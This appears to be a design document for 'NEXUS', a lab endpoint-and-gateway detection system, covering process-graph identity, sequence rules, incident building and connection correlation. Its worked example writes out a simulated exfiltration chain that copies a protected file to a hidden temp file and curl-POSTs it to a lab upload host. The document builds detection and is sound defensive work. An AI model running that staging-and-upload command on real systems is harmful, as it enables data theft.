# NEXUS — Correlation and Attack Reconstruction (implementation-level)

Two correlators, deliberately different in nature:

| | Endpoint correlator (`nexus_endpoint_core`) | Central correlator (`server/correlator`) |
|---|---|---|
| Question | "Which process did what, and which processes are related?" | "Which connection the gateway routed is the one this process opened?" |
| Data structure | In-memory process graph + per-process event lists | Indexed PostgreSQL tables of connections and flows |
| Nature | Deterministic, identity-based | Deterministic, tuple+time-based with explicit uncertainty |
| Output | `Incident` (versioned) | `IncidentCorrelation` rows + `NETWORK_FLOW` relationships |

---

## 1. Process identity (the foundation)

`process_instance_id = "<endpoint_id>:<native_id>"`

| OS | `native_id` | Parent | Fallback |
|---|---|---|---|
| Linux | Tetragon `process.exec_id` (base64 of `nodename:start_ktime:pid`) | `process.parent_exec_id` | kprobe events whose `exec_id` is not in the graph: resolve by `pid` + `start_time` within 10 ms from the adapter's live table; mark `attributes.identity_resolution="pid_start_time"`; edge basis becomes `inferred`. |
| Windows | Sysmon `ProcessGuid` | `ParentProcessGuid` (EID 1) | Events carrying only `ProcessId` (e.g., Security 4663 if enabled): resolve by PID against live table; mark the same way. |

Rules:
- A PID is never used as a key. It is stored for display and for fallback only.
- `process_exit` closes a node (`end_time`); closed nodes are retained for `retention_seconds` (600) so late events (flows, exits of children) still attach.
- Unknown parent → create a **placeholder node** (`binary: "<unknown>"`, `placeholder: true`) and record a `gap` ("parent process not observed; agent started after it").
- Windows, sensor-filtered starts: on the laptop dev profile Sysmon logs EID 1 only for lab-related processes, so EID 3/11/22/26 can name a ProcessGuid that has no node. The adapter creates a placeholder node for it (`binary` from `Image`, `identity_resolution="placeholder"`); the incident gets `PARENT_NOT_OBSERVED`/`IDENTITY_INFERRED` and confidence at most `medium`. A `process_exit` for an unknown `process_instance_id` is ignored.
- A parent PID of 0 (or any non-positive `ppid`) means **unknown**: it is neither proof that a process has no parent nor a contradictory observation. A root with no parent identity always gets `PARENT_NOT_OBSERVED`.
- Agent start: Tetragon reports pre-existing processes with `flags: procFS`; Sysmon does not. The Windows adapter does not seed the graph from a process list: a listed process has no `ProcessGuid`, so the seed could never be the parent that a later EID 1 names. Such a parent becomes a placeholder node through its `ParentProcessGuid`, with the gap `PARENT_NOT_OBSERVED`.

## 2. Endpoint graph

```python
@dataclass
class ProcessNode:
    process_instance_id: str
    parent_process_instance_id: str | None
    pid: int
    binary: str
    command_line: str
    user: str | None
    start_time_utc: datetime
    end_time_utc: datetime | None = None
    sha256: str | None = None
    placeholder: bool = False
    children: set[str] = field(default_factory=set)
    file_events: list[str] = field(default_factory=list)      # event_ids
    network_events: list[str] = field(default_factory=list)
    dns_events: list[str] = field(default_factory=list)
    rule_hits: list[str] = field(default_factory=list)        # rule ids already matched on this node

class ProcessGraph:
    nodes: dict[str, ProcessNode]
    events: dict[str, HostEvent]           # bounded LRU; full copies also in SQLite
    live_by_pid: dict[int, str]            # pid -> process_instance_id (current)
    def apply(self, ev: HostEvent) -> ProcessNode   # returns affected node
    def ancestors(self, pid_id, max_depth=5) -> list[ProcessNode]
    def descendants(self, pid_id, max_depth=5, since=None) -> list[ProcessNode]
    def lineage_contains(self, candidate, root, max_depth) -> bool
    def events_for(self, node_ids, types, window) -> list[HostEvent]
    def gc(self)                           # retention + max_nodes
```

Edge semantics (all `observed` unless stated):
- `PARENT_OF(parent → child)` from `process_start.parent_process_instance_id`. It is `observed` only when the child's own included `process_start` names the parent, both identities are native (neither is a placeholder or a fallback) and no included event of the child names another parent. Only a natively identified event of a child seen starting is a definitive contradiction; a disagreement from an event with an uncertain identity attribution (`pid_start_time`, `unknown`) is disclosed with a gap and keeps the edge `inferred`, it does not disprove it. A native non-start event of the child that names the parent supports an `inferred` edge (with a gap), never an `observed` one. A parent link no included event names is omitted with a gap, and the node's `parent_process_instance_id` may still hold the graph's value, which alone does not verify a lineage.
- `ACCESSED_FILE(process → file)` from `file_access`.
- `CONNECTED_TO(process → remote endpoint)` from `network_connect`.
- `RESOLVED(process → domain)` from `dns_query`.
- `NETWORK_FLOW(connection → gateway record)` — added only by the server.

## 3. Rule engine

Rule format: `contracts/rules/RULE-FORMAT.md`. Three kinds:

- **single** — one event matches a predicate (e.g., shell started by an office-like parent).
- **sequence** — N steps, each a predicate over an event type, bound together by **lineage** (`same`, `child_of`, `descendant_of(max_depth)`) and a **window**. Order is optional (`ordered: true|false`).
- **threshold** — count of distinct values of a field (e.g., `dst_port`) over events of one process (or its lineage) within a window ≥ N (port scan).

Evaluation strategy (cheap and adequate for lab event rates, which are tens of events/second; implemented in `endpoint-core/nexus_endpoint_core/engine.py`, whose docstring is the detailed reference):
1. Every applied event that satisfies a sequence step's `where` is kept as a bounded **candidate** for that step (`EngineLimits.max_candidates_per_step`), with its event time and its arrival rank (the order in which `evaluate` accepted it).
2. The same event is also an **anchor** at every step it satisfies, *whichever step that is*, for ordered and unordered rules alike, so a sequence completed by a late, out-of-order event is still found. For each anchor position, bind the other steps from their candidates by a bounded backtracking search (`max_search_candidates` per step; one `max_search_nodes` budget shared by all positions of the rule and event) such that: every step has a distinct event; the earliest and latest bound **event times** are at most `window_seconds` apart (inclusive); for `ordered: true`, steps follow the listed order by event time, with equal timestamps ordered by arrival rank (never by event id); and each `lineage` holds on the current process graph. The search **enumerates distinct roots**: each complete binding's root is computed (section 4 rule 1), the first binding found for a root is its preferred one, equivalent bindings of the same root are dropped, and one detection is reported per distinct `(rule, root)`, each with its own evidence. Per step, the candidate nearest in time to the anchor is tried first, then the latest arrival, so the result is deterministic. When a limit stops the search, the roots already found are reported and the possible loss is counted (`sequence_searches_exhausted`, `sequence_searches_truncated`, `sequence_candidates_unavailable`).
3. A detection's `matched_at` is the **latest bound event time** (logical completion of the sequence). `trigger_event_id` is the event whose evaluation completed it, and it is always one of the bindings; with out-of-order delivery it may be stamped earlier than `matched_at`. The root climb starts at the process of the earliest bound event (section 4). Event time decides order, windows and suppression; arrival order only breaks timestamp ties.
4. `threshold` rules (`scope: process`; `lineage(N)` is refused at startup): count distinct values of the field per `(rule, process_instance_id, group)` over inclusive sliding windows of event time. Each value keeps a few real witness events, thinned so that dropping one never changes which windows contain the value. Every event is checked against every window that contains it, so a late event can complete a past window. Evidence is one witness per counted value inside the reported window plus the triggering event. Completeness holds for events within `threshold_lateness_seconds` of the newest event time; later ones, and every capacity removal that could matter, are counted (`threshold_*` in `EngineStats`).
5. Suppress re-firing: for single and sequence rules a `(rule_id, root_process_instance_id)` pair, for threshold rules a `(rule_id, counting process_instance_id)` pair (the root is still reported), is suppressed while its entry has not expired at the detection's `matched_at`; each repeat moves the expiry to its own time plus `incident_window_seconds`, so the window slides. Later matching events are **added as evidence** to the open incident instead (→ new `incident_version`).

Predicate operators (closed set): `equals`, `in`, `prefix_any`, `endswith_any`, `contains_any`, `regex`, `in_cidr`, `not_in_cidr`, `gte`, `lte`. Field paths are the `HostEvent` fields (`binary`, `command_line`, `user`, `file.path`, `file.operation`, `network.dst_ip`, `network.dst_port`, `network.direction`, `dns.query`).

## 4. Incident builder

Input: `RuleMatch{rule, bindings: {step: event_id}, root: process_instance_id}`.

1. **Root** = the highest-ancestor process among bound events, limited to `rule.context.max_ancestors` (default 3) above the earliest bound process. Rationale: the story starts where the suspicious lineage starts (e.g., `python3`), not at `systemd`.
2. **Process set** = root + all bound processes + processes on the paths between them + descendants of bound processes started within the window (default 60 s) — capped at 50 nodes (`gap` if truncated).
3. **Evidence** = bound events (`role: "matched"`) + process_start/exit events of the process set (`role: "context"`) + file/network/dns events of the process set within the window (`role: "context"`), capped at 200 (`gap` if truncated). Each evidence item embeds the full normalized `HostEvent` so the server never needs raw telemetry.
4. **Relationships** from §2 for the process set; each carries `evidence_event_ids` and `basis`.
5. **Connections** = one entry per `network_connect` event in evidence (5-tuple, direction, `first_seen_utc`, `process_instance_id`, `evidence_event_ids`).
6. **technique_ids** = union of `rule.technique_ids` for all matched rules (never guessed per event).
7. **severity** = max over matched rules; **confidence**, decided in this order, `low` first:
   - `low`: a lineage the rule requires (`child_of`, `descendant_of`) cannot be established from the published `PARENT_OF` relationships, because a link on the path from the bound process to the `of` process is omitted (no included event names the parent) or definitively contradicted by a natively identified event of the child (a disagreement from an event with an uncertain identity attribution is disclosed but is not a contradiction). The engine verified the lineage on its graph, so this is a valid detection the incident cannot prove, not an invalid one. Agreed: identity uncertainty in a `same` lineage or a threshold stays `medium` while the required condition is still verifiable; `low` is for a condition that cannot be established.
   - `medium`: any placeholder process or non-native identity anywhere in the incident (`docs/07` §2.8), or an omitted, disputed, placeholder or non-start-supported parent link on the matched path (the root, the bound processes and the chains between them).
   - `high`: otherwise. The root's own unobserved parent (a placeholder, a missing node, or no parent identity) needs a `PARENT_NOT_OBSERVED` gap but does not lower confidence by itself.
   - Threshold witness truncation reports `EVIDENCE_TRUNCATED` without lowering confidence: the engine keeps at least `min_distinct` witnesses. A match that binds fewer cannot prove its threshold and is refused, never published at a lower confidence. Single and threshold rules have no lineage, so they are never `low` under this rule.
8. **gaps** = structured list (`code`, `message`), e.g., `PARENT_NOT_OBSERVED`, `FILE_READ_NOT_OBSERVABLE_ON_WINDOWS`, `EVIDENCE_TRUNCATED`, `IDENTITY_INFERRED`.
9. **local_response** = `{action, status, dry_run, result_ref}` if the rule declared a response.
10. Serialize → validate against `incident.schema.json` → SQLite → outbox.

Update policy: while the incident is open (`last_evidence + incident_window_seconds > now`), new events for the process set append evidence and bump `incident_version`; the outbox sends the full document again (`PUT`-like semantics via POST upsert). After the window closes, the incident is `closed`; further activity starts a new incident that references the previous one (`related_incident_ids`).

## 5. Central correlator (the algorithm)

### 5.1 Normalization
```python
def key(conn) -> tuple:            # host-reported
    return (conn.protocol, conn.src_ip, conn.src_port, conn.dst_ip, conn.dst_port)

def gw_keys(row) -> set[tuple]:    # conntrack "original" direction = initiator → responder
    k = (row.protocol, row.orig_src_ip, row.orig_src_port, row.orig_dst_ip, row.orig_dst_port)
    r = (row.protocol, row.orig_dst_ip, row.orig_dst_port, row.orig_src_ip, row.orig_src_port)
    return {k, r}
```
Host `direction=outbound` must correspond to gateway original direction; `inbound` to reversed. A direction mismatch is a **negative** signal, not a disqualifier (Windows Sysmon reports accepted connections with `Initiated=false`, which is fine).

### 5.2 Matching
```python
T = settings.MATCH_TOLERANCE_SECONDS      # default 5.0; set from the Week-1 measurement
W = settings.PENDING_RETRY_SECONDS        # default 600

def correlate(incident, conn):
    rows = db.query("""
        SELECT * FROM gateway_connections
        WHERE protocol = :p
          AND ((orig_src_ip=:sip AND orig_src_port=:sp AND orig_dst_ip=:dip AND orig_dst_port=:dp)
            OR (orig_src_ip=:dip AND orig_src_port=:dp AND orig_dst_ip=:sip AND orig_dst_port=:sp))
          AND first_seen_utc BETWEEN :t - :T AND :t + :T
    """, p=conn.protocol, sip=conn.src_ip, sp=conn.src_port, dip=conn.dst_ip, dp=conn.dst_port,
         t=conn.first_seen_utc, T=T)

    scored = []
    for r in rows:
        s = 0.0
        s += 1.0                                                   # tuple match (either direction)
        s += 0.5 if direction_consistent(conn, r) else -0.5
        s += 0.5 if endpoint_owns_ip(incident.endpoint_id, conn.src_ip if conn.direction=="outbound" else conn.dst_ip) else -1.0
        s += max(0.0, 0.5 - abs((r.first_seen_utc - conn.first_seen_utc).total_seconds()) / T)
        scored.append((s, r))

    strong = [(s, r) for s, r in scored if s >= 1.5]
    if len(strong) == 1:
        return Matched(row=strong[0][1], score=strong[0][0])
    if len(strong) > 1:
        return Ambiguous(candidates=strong)         # never pick a winner
    if conn.first_seen_utc > now() - W:
        return Pending()                            # retried on every new registry row
    return Unmatched()
```
Why `score ≥ 1.5`: tuple match (1.0) + at least one of {direction consistent, endpoint owns the IP, close in time}. Port reuse within `T` by the same host is the only realistic way to get two strong candidates in the lab; it is reported as ambiguous and listed, which is the honest answer.

### 5.3 Attaching evidence
On `Matched`:
- Insert `incident_correlations(incident_id, incident_version, connection_id, gateway_connection_id, state, score, matched_at)`.
- Add server-side relationship `NETWORK_FLOW` with `basis: observed`, `evidence: [gateway_connection_id] + flow_ids`.
- Attach every `gateway_flows` row linked to that connection, including `ml` verdicts — **normal flows are attached too**. Flows that arrive later (expiry) trigger `incident.updated`.

On `Ambiguous`: store all candidates; dashboard shows them; an analyst may pin one manually (recorded as `basis: inferred`, `note: "analyst pinned"`). When a newer incident version is again `Ambiguous` for the same connection and the pinned gateway connection is still a candidate, the pin is carried to that version (`basis: inferred`, the analyst's note plus the originally pinned version); any other result for the new version stands as computed, and a wrong pin follows later versions until an unpin route exists.

On `Pending`: a scheduler re-runs `correlate` for pending items whenever `connection_registry` inserts rows, and once a minute; after `W`, a connection with no strong candidate becomes `unmatched`, and `note` says why. `NO_QUALIFYING_GATEWAY_RECORD`: only weak candidates were found. `NO_GATEWAY_RECORD`: the registry recorded without interruption during the whole of [t − T, t + T], the endpoint clock offset is known, and there is no record of this IPv4 connection. `REGISTRY_COVERAGE_UNKNOWN`: every other case. `NO_GATEWAY_RECORD` does not prove that no packet reached the gateway: a connection whose first packet the gateway drops has no conntrack record either.

### 5.4 Reverse direction (network → host)
When `flow_service` writes a flow with `ml.label == "suspicious"` that is routed, linked to a `gateway_connections` row, and the primary copy (§5.5):
1. Insert one `network_alerts` row per gateway connection and NOTIFY `nexus_alert` (SSE `network_alert.created`). Its `incident_id` is the incident whose correlation for that `gateway_connection_id` is `matched` (the correlator's decision, §5.3), else null. No second tuple lookup is made, so an alert never attaches to an incident the correlator judged ambiguous or unmatched.
2. When the correlator later matches an incident connection to that `gateway_connection_id`, it sets `network_alerts.incident_id` in the same transaction (alerts already linked keep their incident). Both sides take the same per-connection advisory lock, so neither misses the other's row.

An alert is raised only for a routed, linked flow. A suspicious flow that is unlinked (no conntrack row, so direction and scope are unconfirmed) or gateway-internal is stored but raises no alert. This is narrower than the first design, which alerted on any suspicious flow with no matching incident. A linked flow is shown in the incident view when its gateway connection is matched to the incident (§5.3), whatever its label. An unlinked flow is not shown in any incident.

The dashboard hears about these changes live (SSE `incident.updated` on `nexus_event`): the correlator sends one whenever it writes or changes a correlation row (any state, including the first `pending`; a sweep that changes nothing sends none), an analyst pin sends one, and nexus-flows sends one to every incident matched on a connection when a new flow for it is stored (a replay sends none).

No global "every flow × every process" join is ever performed.

### 5.5 Flow ↔ connection linking and interface dedupe
`flow_service` sees a cross-subnet connection on both internal interfaces. Linking rule: a flow attaches to the `gateway_connections` row with the same tuple (either direction) whose `[first_seen, last_seen or now]` overlaps the flow's `[first_seen_ms, last_seen_ms]` ± 2 s. Two flows (one per interface) for the same connection are stored with `capture_interface`; features/ML from the **ingress** interface copy (interface of the initiator's subnet) are the ones shown; the other is kept with `duplicate_of`.

### 5.6 Time
- All timestamps UTC ISO-8601 with milliseconds.
- Endpoint heartbeat includes `clock_offset_ms` (half-RTT corrected against the server clock); the correlator applies the offset to incident timestamps if `|offset| > 250 ms` and records it in the correlation row.
- `T` is set from the Week-1 experiment: 50 harmless cross-subnet connections, record `Δ = gateway.first_seen − host.first_seen`; `T = max(2.0, 3 × max|Δ|)`.

## 6. Server tables (PostgreSQL)

```sql
endpoints(endpoint_id PK, os, ip_addresses text[], token_hash, last_heartbeat_utc, clock_offset_ms, agent_version)
incidents(endpoint_id, incident_id, incident_version, document jsonb, status, severity, detected_at_utc, received_at_utc, PRIMARY KEY(endpoint_id, incident_id))
incident_connections(id PK, endpoint_id, incident_id, connection_id, protocol, src_ip inet, src_port int, dst_ip inet, dst_port int, direction, first_seen_utc timestamptz)
gateway_connections(gateway_connection_id PK, protocol, orig_src_ip inet, orig_src_port int, orig_dst_ip inet, orig_dst_port int, first_seen_utc, last_seen_utc, ingress_interface, src_endpoint_id, dst_endpoint_id, packets_orig bigint, bytes_orig bigint, packets_reply bigint, bytes_reply bigint, state)
  INDEX (protocol, orig_src_ip, orig_src_port, orig_dst_ip, orig_dst_port, first_seen_utc)
  INDEX (protocol, orig_dst_ip, orig_dst_port, orig_src_ip, orig_src_port, first_seen_utc)
gateway_flows(flow_id PK, gateway_connection_id FK null, capture_interface, duplicate_of null, protocol, src_ip, src_port, dst_ip, dst_port, first_seen_utc, last_seen_utc, features jsonb, feature_version, ml_label, ml_score, model_version, application_name)
incident_correlations(id PK, endpoint_id, incident_id, incident_version, connection_id, gateway_connection_id null, state, score, candidates jsonb, clock_offset_applied_ms, updated_utc)
network_alerts(alert_id PK, flow_id FK, gateway_connection_id, ml_label, ml_score, created_utc, incident_id null)
ti_indicators(type, value PK(type,value), source, first_seen, tags text[], raw jsonb)
ti_lookups(id PK, indicator_type, value, provider, result jsonb, fetched_utc)
response_commands(command_id PK, target_kind, endpoint_id null, action, params jsonb, requested_by, created_utc, status, dry_run)
response_results(command_id FK, executed_utc, status, detail jsonb)
```

## 7. Worked example (Scenario L1, see 07-DEMO-AND-EVALUATION.md)

1. `python3 /lab/scenarios/l1_stage_and_send.py` → `bash -c "cat /lab/protected/confidential.txt > /tmp/.x"` → `curl -s -X POST --data-binary @/tmp/.x http://192.168.20.10:8443/upload`.
2. Tetragon: exec(python3), exec(bash, parent=python3), kprobe security_file_permission(/lab/protected/confidential.txt, READ) by `cat` (child of bash), exec(curl, parent=bash), tcp_connect 192.168.10.10:51542 → 192.168.20.10:8443.
3. Rule `NX-LIN-001` (sequence: interpreter → shell descendant → protected read in lineage → outbound connect in lineage, window 60 s) binds; incident `linux-vm-01:INC-2026…-0001` v1, root = python3, processes {python3, bash, cat, curl}, connections [51542→8443], techniques [T1059.004, T1005, T1041].
4. Gateway: conntrack NEW at SYN → `gateway_connections` row (ingress `ens-lin`); POST incident arrives ~1 s later; correlator finds one row, direction consistent, `linux-vm-01` owns 192.168.10.10, Δt=12 ms → score 2.5 → `matched`.
5. 15 s after the upload finishes, NFStream expires the flow → features → RF says `benign` (0.07) → attached anyway; dashboard shows "matched to gateway flow; IDS verdict: benign" — proving correlation does not depend on the IDS.
6. TI: SHA-256 of `/lab/scenarios/l1_stage_and_send.py` is unknown; dst `192.168.20.10` carries the `lab-test` tag from the local indicator table → enrichment panel populated.
